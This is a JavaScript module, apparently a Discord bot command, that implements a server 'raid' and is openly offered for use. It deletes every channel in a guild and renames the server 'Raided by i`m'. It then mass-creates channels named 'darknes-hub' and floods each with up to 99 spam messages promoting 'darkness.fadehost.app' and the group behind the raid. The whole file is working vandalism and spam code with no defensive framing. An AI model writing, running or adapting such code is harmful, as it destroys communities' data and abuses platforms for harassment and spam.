'use strict';

const { esperar } = require('./util');
const log = require('../log');

const NOMBRE = 'darknes-hub';
const TITULO = 'Raided by i`m';

const TEXTOS = [
  'DARKNES HUB',
  'RAIDED',
  'no hay vuelta atrás',
  'entra al discord o pierdes',
  'darkness.fadehost.app',
  '99',
  'canales infinitos',
  'D.Raid',
  'el servidor es nuestro',
  'nadie duerme',
  'raid by i`m',
  'esto ya no se arregla',
  'más rápido',
  'DARKNES HUB SE APODERA'
];

function limitar(n, min, max, porDefecto) {
  const v = Number(n);
  if (!v || Number.isNaN(v)) return porDefecto;
  return Math.min(Math.max(Math.round(v), min), max);
}

async function raid(guild, canal, opciones, avisar) {
  const cuantos = limitar(opciones.canales, 1, 50, 20);
  const porCanal = limitar(opciones.mensajes, 1, 99, 99);

  const previos = [...guild.channels.cache.values()];
  await Promise.all(previos.map((c) => c.delete('Raid').catch(() => {})));
  await guild.setName(TITULO).catch(() => {});

  avisar('Borrados ' + previos.length + ' canales · servidor renombrado');

  const creados = [];
  for (let i = 0; i < cuantos; i += 6) {
    const lote = [];
    for (let j = i; j < Math.min(i + 6, cuantos); j++) {
      lote.push(guild.channels.create({ name: NOMBRE, type: 0, reason: 'Raid' }).catch(() => null));
    }
    const hechos = await Promise.all(lote);
    for (const c of hechos) if (c) creados.push(c);
    avisar('Canales ' + creados.length + '/' + cuantos);
    await esperar(180);
  }

  if (!creados.length) return { error: 'No se creó ningún canal. Revisa el límite del servidor.' };

  const total = creados.length * porCanal;
  let enviados = 0;
  let pintando = false;

  const reloj = setInterval(async () => {
    if (pintando) return;
    pintando = true;
    await avisar('Mensajes ' + enviados + '/' + total);
    pintando = false;
  }, 2500);

  await Promise.all(
    creados.map(async (c, indice) => {
      for (let k = 0; k < porCanal; k++) {
        try {
          await c.send(TEXTOS[(k + indice) % TEXTOS.length]);
          enviados++;
        } catch (e) {}
      }
    })
  );

  clearInterval(reloj);

  log.bot('raid: ' + creados.length + ' canales · ' + enviados + ' mensajes');

  return { borrados: previos.length, canales: creados.length, mensajes: enviados };
}

module.exports = { raid };